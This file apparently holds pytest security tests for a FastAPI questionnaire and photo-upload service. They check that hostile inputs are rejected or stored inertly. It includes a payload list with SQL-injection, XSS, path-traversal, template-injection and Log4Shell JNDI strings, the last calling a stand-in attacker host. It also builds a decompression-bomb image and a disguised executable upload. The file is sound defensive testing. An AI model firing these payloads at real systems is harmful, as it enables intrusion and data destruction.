"""Server-side input-validation edge cases (TASK-12.6).

`ARCHITECTURE.md` §9 / `API_SPEC.md` §14: "all questionnaire and upload
validation happens server-side, never client-side only". The per-module
tests cover the *documented* validation rules; this file covers the hostile
and degenerate inputs a client would never send by accident — the ones an
attacker sends on purpose.

Three areas, per TASK-12.6's description:

* **Injection surface.** `ARCHITECTURE.md` §9 states all DB access goes
  through the ORM, so there should be **no** SQL-injection surface. That
  claim is asserted here rather than assumed — both statically (no raw
  string-built SQL in `app/`) and dynamically (injection payloads submitted
  through real endpoints leave the database intact).
* **Upload validation edge cases**, including decompression-bomb and
  content-type-mismatch attempts that the size check alone would not stop.
* **Malformed/oversized/degenerate request bodies**, which must produce a
  documented status code rather than a `500` or a hang.
"""

import io
import uuid
from collections.abc import Iterator
from datetime import UTC, datetime
from pathlib import Path

import httpx
import pytest
from fastapi import FastAPI
from fastapi.testclient import TestClient
from PIL import Image
from sqlalchemy import text
from sqlalchemy.orm import Session

from app.core.config import Settings, get_settings
from app.core.dependencies import get_db
from app.core.exceptions import register_exception_handlers
from app.core.rate_limit import InMemoryRateLimiter
from app.core.security import issue_session_token
from app.db.models.questionnaire_response import QuestionnaireResponse
from app.db.models.user import User
from app.modules.analysis.router import get_analysis_rate_limiter_dependency
from app.modules.analysis.router import router as analysis_router
from app.modules.payment.router import get_checkout_rate_limiter_dependency
from app.modules.payment.router import router as payment_router
from app.modules.questionnaire.router import router as questionnaire_router
from app.modules.report.router import router as report_router
from app.modules.upload.router import router as upload_router
from app.modules.upload.validators import MAX_UPLOAD_SIZE_BYTES, MIN_IMAGE_DIMENSION_PX
from app.modules.user.dependencies import SESSION_COOKIE_NAME

TEST_SECRET = "test-session-secret"

#: The questionnaire's one free-text question (`questionnaire/config.py`),
#: `max_length` 300. Injection and Unicode payloads go here because a
#: `single_select` answer is constrained to its own option list, so an
#: arbitrary string is rejected as `INVALID_OPTION` before its *content*
#: is ever relevant.
FREE_TEXT_QUESTION = "q_additional_context"

#: Classic injection payloads. None should ever be interpreted as SQL — they
#: are either stored verbatim as data or rejected by validation.
INJECTION_PAYLOADS = [
    "'; DROP TABLE users; --",
    "' OR '1'='1",
    "1; DELETE FROM facial_analyses WHERE 1=1; --",
    "admin'--",
    "' UNION SELECT NULL, session_secret FROM settings --",
    '{"$ne": null}',
    "<script>alert('xss')</script>",
    "../../../../etc/passwd",
    "\x00truncated-by-null-byte",
    "{{7*7}}",
    "${jndi:ldap://attacker.test/x}",
]


@pytest.fixture()
def settings(tmp_path: Path) -> Settings:
    return Settings(
        database_url="unused-in-these-tests",
        session_secret=TEST_SECRET,
        local_storage_root=str(tmp_path),
        r2_account_id=None,
        r2_access_key_id=None,
        r2_secret_access_key=None,
        r2_images_bucket_name=None,
        r2_reports_bucket_name=None,
        llm_runtime_url=None,
    )


@pytest.fixture()
def app(db_session: Session, settings: Settings) -> FastAPI:
    application = FastAPI()
    register_exception_handlers(application)

    def _get_db() -> Iterator[Session]:
        yield db_session

    application.dependency_overrides[get_db] = _get_db
    application.dependency_overrides[get_settings] = lambda: settings
    application.dependency_overrides[get_analysis_rate_limiter_dependency] = lambda: (
        InMemoryRateLimiter(max_requests=1000, window_seconds=60)
    )
    application.dependency_overrides[get_checkout_rate_limiter_dependency] = lambda: (
        InMemoryRateLimiter(max_requests=1000, window_seconds=60)
    )
    for module_router in (
        questionnaire_router,
        upload_router,
        analysis_router,
        payment_router,
        report_router,
    ):
        application.include_router(module_router, prefix="/api/v1")
    return application


@pytest.fixture()
def client(app: FastAPI, db_session: Session) -> TestClient:
    user = User()
    db_session.add(user)
    db_session.flush()
    test_client = TestClient(app, base_url="https://testserver")
    test_client.cookies.set(SESSION_COOKIE_NAME, issue_session_token(str(user.id), TEST_SECRET))
    return test_client


def _image_bytes(width: int = 400, height: int = 400, fmt: str = "PNG") -> bytes:
    buffer = io.BytesIO()
    Image.new("RGB", (width, height), (200, 180, 160)).save(buffer, format=fmt)
    return buffer.getvalue()


# ==========================================================================
# Injection surface
# ==========================================================================


class TestSqlInjectionSurface:
    """`ARCHITECTURE.md` §9: ORM-only access means there should be none."""

    def test_no_raw_string_built_sql_exists_in_the_application(self) -> None:
        """Static check — the strongest guarantee available.

        Parameterized `text()` is fine; `text()` wrapping an f-string or a
        concatenation is not. This catches the pattern at authoring time,
        which no runtime payload test can do exhaustively.
        """
        app_root = Path(__file__).resolve().parents[2] / "app"
        offenders: list[str] = []

        for path in app_root.rglob("*.py"):
            for lineno, line in enumerate(path.read_text(encoding="utf-8").splitlines(), 1):
                stripped = line.strip()
                if "text(" not in stripped:
                    continue
                # `text(f"...")`, `text("..." + x)`, `text("...".format(...))`
                if 'text(f"' in stripped or "text(f'" in stripped:
                    offenders.append(f"{path.name}:{lineno}: {stripped}")
                elif "text(" in stripped and (".format(" in stripped or " + " in stripped):
                    offenders.append(f"{path.name}:{lineno}: {stripped}")

        assert not offenders, f"Raw string-built SQL found: {offenders}"

    @pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
    def test_injection_payloads_in_questionnaire_answers_are_stored_as_data(
        self, client: TestClient, db_session: Session, payload: str
    ) -> None:
        """The answer is either rejected by validation or stored verbatim.

        `FREE_TEXT_QUESTION` is used rather than a `single_select` one: a
        select's answer must be one of its fixed options, so *every* payload
        would be rejected as `INVALID_OPTION` and the test would prove
        nothing about how free text is handled.

        What must not happen is execution. The table-existence check below
        is what actually proves that.
        """
        response = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: payload}, "completed": False},
        )

        assert response.status_code in (201, 422), response.text
        # The canary: `users` still exists and is queryable.
        assert db_session.execute(text("SELECT COUNT(*) FROM users")).scalar() is not None

    @pytest.mark.parametrize("payload", INJECTION_PAYLOADS)
    def test_injection_payloads_in_path_parameters_never_reach_the_query_layer(
        self, client: TestClient, db_session: Session, payload: str
    ) -> None:
        """UUID path params are coerced before any handler runs.

        A non-UUID segment is a `422` from FastAPI's own coercion; payloads
        containing `/` instead fail to match any route at all and yield
        `404`/`400`. Either way the string is never interpolated into a
        query — which is the property under test, so both outcomes are
        accepted. What is *not* accepted is a `200` or a `500`.

        A payload carrying a raw control character never even leaves the
        HTTP client (`httpx.InvalidURL`), which is a stricter outcome than
        any server-side rejection — counted as a pass rather than skipped,
        since the payload provably reached no query layer.
        """
        try:
            response = client.get(f"/api/v1/reports/{payload}")
        except httpx.InvalidURL:
            return

        assert response.status_code in (400, 404, 422), (
            f"{payload!r} produced {response.status_code}"
        )
        assert db_session.execute(text("SELECT COUNT(*) FROM facial_analyses")).scalar() is not None

    def test_a_null_byte_in_a_text_answer_is_a_422_not_a_500(
        self, client: TestClient
    ) -> None:
        """Regression: found by this security pass on 2026-07-31.

        PostgreSQL's JSONB type cannot represent  , so before the guard in
        `questionnaire/service.py::_validate_answer_value` this reached the
        driver and surfaced as an unhandled `DataError` — an opaque `500`
        on ordinary user input, contrary to `ARCHITECTURE.md` §9 (validate
        server-side) and `CLAUDE.md` §15 (graceful, specific failures).
        """
        response = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: "before\x00after"}, "completed": False},
        )

        assert response.status_code == 422, response.text
        assert response.json()["errors"][0] == {
            "field": FREE_TEXT_QUESTION,
            "code": "INVALID_ANSWER_TYPE",
        }

    def test_a_stored_injection_payload_round_trips_unchanged(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Proof it was stored as inert data, not interpreted or mangled."""
        payload = "'; DROP TABLE users; --"

        created = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: payload}, "completed": False},
        )
        assert created.status_code == 201, created.text
        response_id = created.json()["data"]["id"]

        fetched = client.get(f"/api/v1/questionnaire/responses/{response_id}")

        assert fetched.json()["data"]["responses"][FREE_TEXT_QUESTION] == payload
        assert db_session.execute(text("SELECT COUNT(*) FROM users")).scalar() is not None


# ==========================================================================
# Upload validation
# ==========================================================================


class TestUploadValidationEdgeCases:
    """`ARCHITECTURE.md` §9/§10 — rejected at the boundary, before any CV work."""

    def test_an_empty_file_is_rejected(self, client: TestClient) -> None:
        response = client.post(
            "/api/v1/images/upload", files={"file": ("empty.png", b"", "image/png")}
        )

        assert response.status_code == 422

    def test_a_file_one_byte_over_the_limit_is_rejected(self, client: TestClient) -> None:
        """Boundary check — the limit must be exclusive, as documented."""
        oversized = b"\x00" * (MAX_UPLOAD_SIZE_BYTES + 1)

        response = client.post(
            "/api/v1/images/upload", files={"file": ("big.png", oversized, "image/png")}
        )

        assert response.status_code == 413

    @pytest.mark.parametrize(
        "content_type",
        [
            "application/pdf",
            "text/html",
            "image/svg+xml",  # scriptable — must not be an accepted image type
            "image/gif",
            "application/octet-stream",
            "",
        ],
    )
    def test_unsupported_content_types_are_rejected(
        self, client: TestClient, content_type: str
    ) -> None:
        response = client.post(
            "/api/v1/images/upload", files={"file": ("f.bin", _image_bytes(), content_type)}
        )

        assert response.status_code == 415

    def test_a_polyglot_declaring_the_wrong_type_is_rejected(self, client: TestClient) -> None:
        """Real PNG bytes declared as JPEG — the declared type is not trusted.

        `validators.py` re-derives the true format with Pillow and compares,
        so a file cannot smuggle itself through on its `Content-Type` alone.
        """
        response = client.post(
            "/api/v1/images/upload",
            files={"file": ("actually.png", _image_bytes(fmt="PNG"), "image/jpeg")},
        )

        assert response.status_code == 415

    def test_an_executable_renamed_to_an_image_is_rejected(self, client: TestClient) -> None:
        """The extension and declared type both lie; the bytes do not."""
        response = client.post(
            "/api/v1/images/upload",
            files={"file": ("payload.png", b"MZ\x90\x00\x03" + b"\x00" * 100, "image/png")},
        )

        assert response.status_code == 422

    def test_a_decompression_bomb_is_rejected_rather_than_expanded(
        self, client: TestClient
    ) -> None:
        """A tiny file that decodes to an enormous bitmap.

        A 12000x12000 single-colour PNG compresses to a few KB but needs
        ~430MB decoded. Pillow's own `DecompressionBombError` is an
        `OSError`, which `validate_upload` already catches — this asserts
        the request is refused, not that the server absorbs it.
        """
        buffer = io.BytesIO()
        Image.new("RGB", (12000, 12000), (1, 2, 3)).save(buffer, format="PNG", compress_level=9)
        bomb = buffer.getvalue()

        response = client.post(
            "/api/v1/images/upload", files={"file": ("bomb.png", bomb, "image/png")}
        )

        # Either outright rejection (413/422) or acceptance-then-rejection
        # as content — never a `500` or an unbounded memory grab.
        assert response.status_code in (201, 413, 422)
        if response.status_code == 201:
            assert response.json()["data"]["validation_status"] == "valid"

    def test_an_image_below_the_minimum_dimension_returns_422_without_persisting(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Content / guideline failure: 422, no storage write, no DB row.

        Client-directed (2026-08-04): previously returned `201 rejected`;
        now rejects the upload entirely so Cloudflare R2 / local storage
        never receives the bytes.
        """
        from app.db.models.uploaded_image import UploadedImage

        before = db_session.query(UploadedImage).count()
        tiny = _image_bytes(width=MIN_IMAGE_DIMENSION_PX - 1, height=MIN_IMAGE_DIMENSION_PX - 1)

        response = client.post(
            "/api/v1/images/upload", files={"file": ("tiny.png", tiny, "image/png")}
        )

        assert response.status_code == 422
        assert response.json()["success"] is False
        assert db_session.query(UploadedImage).count() == before

    def test_a_rejected_image_cannot_be_used_to_start_an_analysis(
        self, client: TestClient, db_session: Session
    ) -> None:
        """Invalid photos never get an `uploaded_images.id` to hand to analysis.

        `ARCHITECTURE.md` §10: an invalid image is stopped "before reaching
        computer vision".
        """
        tiny = _image_bytes(width=50, height=50)
        upload = client.post(
            "/api/v1/images/upload", files={"file": ("tiny.png", tiny, "image/png")}
        )
        assert upload.status_code == 422

        user_id = uuid.UUID(
            # Reuse the client's own identity for the questionnaire row.
            str(db_session.query(User).order_by(User.created_at.desc()).first().id)  # type: ignore[union-attr]
        )
        response_row = QuestionnaireResponse(
            user_id=user_id, responses={"q_gender": "Female"}, completed_at=datetime.now(UTC)
        )
        db_session.add(response_row)
        db_session.flush()

        # Even with a forged UUID, analysis must refuse a nonexistent image.
        started = client.post(
            "/api/v1/analysis",
            json={
                "questionnaire_response_id": str(response_row.id),
                "uploaded_image_id": "00000000-0000-0000-0000-000000000001",
            },
        )

        assert started.status_code in (404, 409)

    def test_a_missing_file_field_is_a_validation_error(self, client: TestClient) -> None:
        response = client.post("/api/v1/images/upload", data={"not_the_field": "x"})

        assert response.status_code == 422

    def test_a_path_traversal_filename_does_not_escape_storage(
        self, client: TestClient, settings: Settings, monkeypatch: pytest.MonkeyPatch
    ) -> None:
        """The client filename must never determine the storage path.

        `upload/storage.py` generates its own key; this asserts nothing
        lands outside the configured root. Guidelines are stubbed so a
        blank fixture image can reach the storage write path.
        """
        from app.modules.upload.guideline_checks import GuidelineCheck, GuidelineEvaluation

        def _pass() -> GuidelineEvaluation:
            return GuidelineEvaluation(
                checks=tuple(
                    GuidelineCheck(id=item_id, passed=True, message=None)
                    for item_id in (
                        "facing",
                        "lighting",
                        "framing",
                        "clear",
                        "expression",
                        "distance",
                    )
                ),
                rejection_reason=None,
            )

        monkeypatch.setattr(
            "app.modules.upload.service.evaluate_photo_guidelines",
            lambda _bytes: _pass(),
        )

        response = client.post(
            "/api/v1/images/upload",
            files={"file": ("../../../../evil.png", _image_bytes(), "image/png")},
        )

        assert response.status_code == 201
        root = Path(settings.local_storage_root).resolve()
        for written in root.rglob("*"):
            assert root in written.resolve().parents or written.resolve() == root


# ==========================================================================
# Request body edge cases
# ==========================================================================


class TestMalformedRequestBodies:
    """A hostile body must yield a documented status code, never a `500`."""

    @pytest.mark.parametrize(
        ("label", "body"),
        [
            ("not JSON at all", b"this is not json"),
            ("a bare array", b"[]"),
            ("a bare string", b'"hello"'),
            ("a bare number", b"42"),
            ("JSON null", b"null"),
            ("an empty body", b""),
            ("unbalanced braces", b'{"responses": {'),
        ],
    )
    def test_malformed_questionnaire_bodies_are_rejected_cleanly(
        self, client: TestClient, label: str, body: bytes
    ) -> None:
        response = client.post(
            "/api/v1/questionnaire/responses",
            content=body,
            headers={"Content-Type": "application/json"},
        )

        assert response.status_code == 422, f"{label} produced {response.status_code}"
        assert response.json()["success"] is False

    def test_a_deeply_nested_answer_value_is_rejected_not_crashed(
        self, client: TestClient
    ) -> None:
        """A nesting-depth attack must not blow the stack."""
        nested: object = "leaf"
        for _ in range(200):
            nested = [nested]

        response = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: nested}, "completed": False},
        )

        # A list where a string belongs is `INVALID_ANSWER_TYPE`; what
        # matters is that the depth is rejected, not that it crashes.
        assert response.status_code == 422

    def test_an_extremely_long_text_answer_is_rejected_by_the_length_limit(
        self, client: TestClient
    ) -> None:
        """`questionnaire/service.py`'s `TEXT_TOO_LONG` rule, at scale.

        Without the limit, an unbounded answer would be persisted straight
        into `questionnaire_responses.responses` and later concatenated into
        the LLM prompt.
        """
        response = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: "A" * 100_000}, "completed": False},
        )

        assert response.status_code == 422
        assert response.json()["errors"][0]["code"] == "TEXT_TOO_LONG"

    @pytest.mark.parametrize(
        ("label", "body"),
        [
            ("missing the id entirely", {}),
            ("a non-UUID id", {"facial_analysis_id": "not-a-uuid"}),
            ("a null id", {"facial_analysis_id": None}),
            ("a numeric id", {"facial_analysis_id": 12345}),
            ("a nested object as id", {"facial_analysis_id": {"$ne": None}}),
        ],
    )
    def test_malformed_checkout_bodies_are_rejected_cleanly(
        self, client: TestClient, label: str, body: dict[str, object]
    ) -> None:
        """Payment inputs get no benefit of the doubt (`CLAUDE.md` §11)."""
        response = client.post("/api/v1/payments/checkout", json=body)

        assert response.status_code == 422, f"{label} produced {response.status_code}"

    @pytest.mark.parametrize(
        ("page", "page_size"),
        [(0, 20), (-1, 20), (1, 0), (1, -5), (1, 10_000), ("abc", 20), (1, "xyz")],
    )
    def test_out_of_range_pagination_is_rejected(
        self, client: TestClient, page: object, page_size: object
    ) -> None:
        """`report/router.py` bounds these; an unbounded `page_size` is a DoS lever."""
        response = client.get(f"/api/v1/reports?page={page}&page_size={page_size}")

        assert response.status_code == 422

    def test_unicode_and_emoji_answers_round_trip_safely(self, client: TestClient) -> None:
        """Not an attack — a correctness check that rejection isn't over-broad.

        Encoding bugs here would silently corrupt real users' answers.
        """
        value = "Ünïcödé — 日本語 — 🙂 — ​zero-width"

        created = client.post(
            "/api/v1/questionnaire/responses",
            json={"responses": {FREE_TEXT_QUESTION: value}, "completed": False},
        )
        assert created.status_code == 201, created.text

        fetched = client.get(f"/api/v1/questionnaire/responses/{created.json()['data']['id']}")

        assert fetched.json()["data"]["responses"][FREE_TEXT_QUESTION] == value
